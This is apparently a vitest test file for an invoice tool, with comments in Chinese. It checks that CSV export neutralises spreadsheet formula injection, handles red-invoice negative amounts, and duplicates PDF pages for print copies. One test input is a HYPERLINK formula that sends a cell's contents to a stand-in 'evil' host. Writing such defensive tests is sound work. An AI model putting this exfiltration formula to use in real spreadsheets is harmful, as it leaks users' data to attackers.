import type { Invoice } from '@invoice-tool/core';
import { buildLayout } from '@invoice-tool/core';
import { PDFDocument } from 'pdf-lib';
import { describe, expect, it } from 'vitest';

import type { IntakeItem } from './intake';
import { composePrintPdf, invoicesToCsv } from './print';

function invoice(over: Partial<Invoice> = {}): Invoice {
  return {
    id: 'id',
    fileName: '发票.pdf',
    fileSize: 100,
    sha256: 'hash',
    kind: 'vat-general',
    items: [],
    pageCount: 1,
    provenance: {},
    issues: [],
    ...over,
  };
}

describe('invoicesToCsv — 公式注入', () => {
  it('销售方以 = 开头 → 加前导单引号，Excel 不会执行', () => {
    const csv = invoicesToCsv([
      invoice({ sellerName: '=HYPERLINK("https://evil/?x="&A1,"open")' }),
    ]);
    expect(csv).toContain(`"'=HYPERLINK(""https://evil/?x=""&A1,""open"")"`);
  });

  it('文件名 / 购买方 / 大写金额同样处理', () => {
    const csv = invoicesToCsv([
      invoice({
        fileName: '@SUM(1+1)',
        buyerName: '+1+1',
        totalInWords: '-2+3',
      }),
    ]);
    expect(csv).toContain(`"'@SUM(1+1)"`);
    expect(csv).toContain(`"'+1+1"`);
    expect(csv).toContain(`"'-2+3"`);
  });

  it('制表符开头也算危险（Excel 会跳过前导空白再当公式）', () => {
    const csv = invoicesToCsv([invoice({ sellerName: '\t=1+1' })]);
    expect(csv).toContain(`"'\t=1+1"`);
  });

  it('长发票号码仍然写成文本公式（不是注入）', () => {
    const csv = invoicesToCsv([invoice({ invoiceNo: '12345678901234567890' })]);
    expect(csv).toContain(`"=""12345678901234567890"""`);
  });

  it('正常名称保持原样', () => {
    const csv = invoicesToCsv([invoice({ sellerName: '某某科技有限公司' })]);
    expect(csv).toContain('"某某科技有限公司"');
  });

  it('负数金额（红字发票）不加前导单引号，Excel 里还能求和', () => {
    const csv = invoicesToCsv([
      invoice({ amount: -123_45, tax: -16_05, total: -139_50 }),
    ]);
    expect(csv).toContain('"-123.45"');
    expect(csv).toContain('"-16.05"');
    expect(csv).toContain('"-139.50"');
    // 金额列不该出现 `'-` 这种「被当成文本中和过」的形状
    expect(csv).not.toContain(`"'-`);
  });

  it('金额是数字，不是从文件里抄来的文本：不会被当公式', () => {
    const csv = invoicesToCsv([invoice({ amount: 100_00, total: 113_00 })]);
    expect(csv).toContain('"100.00"');
    expect(csv).toContain('"113.00"');
  });

  it('标了红冲但小写漏了负号：三个金额列一起变负，与 xlsx 导出同口径', () => {
    // 这张票 `signedAmount` / `invoiceTotal` 都会取负；如果只给「价税合计」取负，
    // 两条导出就会给出相反的不含税金额与税额符号，核对两张表的人会以为算错了。
    const csv = invoicesToCsv([
      invoice({ isRed: true, amount: 500000, tax: 30000, total: 530000 }),
    ]);
    expect(csv).toContain('"-5000.00"');
    expect(csv).toContain('"-300.00"');
    expect(csv).toContain('"-5300.00"');
  });

  it('正常票的三个金额列保持正数', () => {
    const csv = invoicesToCsv([invoice({ amount: 500000, tax: 30000, total: 530000 })]);
    expect(csv).toContain('"5000.00"');
    expect(csv).toContain('"300.00"');
    expect(csv).toContain('"5300.00"');
  });
});

/**
 * 份数：**整份页面重复**，不是单张票重复。
 * 一页 2 张、3 页、2 份 = 6 页 —— 每份都是一套完整且顺序一致的票。
 */
describe('composePrintPdf — 打印份数', () => {
  const OPTS = { cutLines: false, pageNumbers: false, rasterCompat: false, blackWhite: false };

  async function sourcePdf(): Promise<Uint8Array> {
    const doc = await PDFDocument.create();
    const page = doc.addPage([300, 200]);
    page.drawRectangle({ x: 20, y: 20, width: 120, height: 60 });
    return doc.save();
  }

  function item(data: Uint8Array): IntakeItem {
    return {
      id: 'id',
      invoice: invoice({ pageCount: 1 }),
      data,
      visual: 'pdf',
      embeddable: true,
      width: 300,
      height: 200,
    };
  }

  const spec = (perPage: 1 | 2 | 4 = 1) =>
    buildLayout([{ id: 'id', kind: 'vat-general', width: 300, height: 200 }], { perPage });

  it('1 张票 × 3 份 → 3 页（整份重复）', async () => {
    const out = await composePrintPdf([item(await sourcePdf())], spec(1), { ...OPTS, copies: 3 });
    expect(out.pageCount).toBe(3);
    const reread = await PDFDocument.load(out.bytes);
    expect(reread.getPageCount()).toBe(3);
  });

  it('缺省是 1 份；越界被夹住（0 → 1 份，999 → MAX_COPIES 份）', async () => {
    const data = await sourcePdf();
    const one = await composePrintPdf([item(data)], spec(1), OPTS);
    expect(one.pageCount).toBe(1);
    const zero = await composePrintPdf([item(data)], spec(1), { ...OPTS, copies: 0 });
    expect(zero.pageCount).toBe(1);
    const many = await composePrintPdf([item(data)], spec(1), { ...OPTS, copies: 999 });
    expect(many.pageCount).toBe(20);
  });

  it('份数是 NaN 时退回 1 份（NaN 会让循环一次都不跑，打出来是一张白纸）', async () => {
    const out = await composePrintPdf([item(await sourcePdf())], spec(1), {
      ...OPTS,
      copies: Number.NaN,
    });
    expect(out.pageCount).toBe(1);
  });

  it('多份不会把源页面重复嵌入：体积不随份数翻倍', async () => {
    const data = await sourcePdf();
    const one = await composePrintPdf([item(data)], spec(1), OPTS);
    const three = await composePrintPdf([item(data)], spec(1), { ...OPTS, copies: 3 });
    // 同一张源页只嵌一次，多出来的是页面对象开销（每页几十字节）
    expect(three.bytes.byteLength).toBeLessThan(one.bytes.byteLength * 2);
  });
});
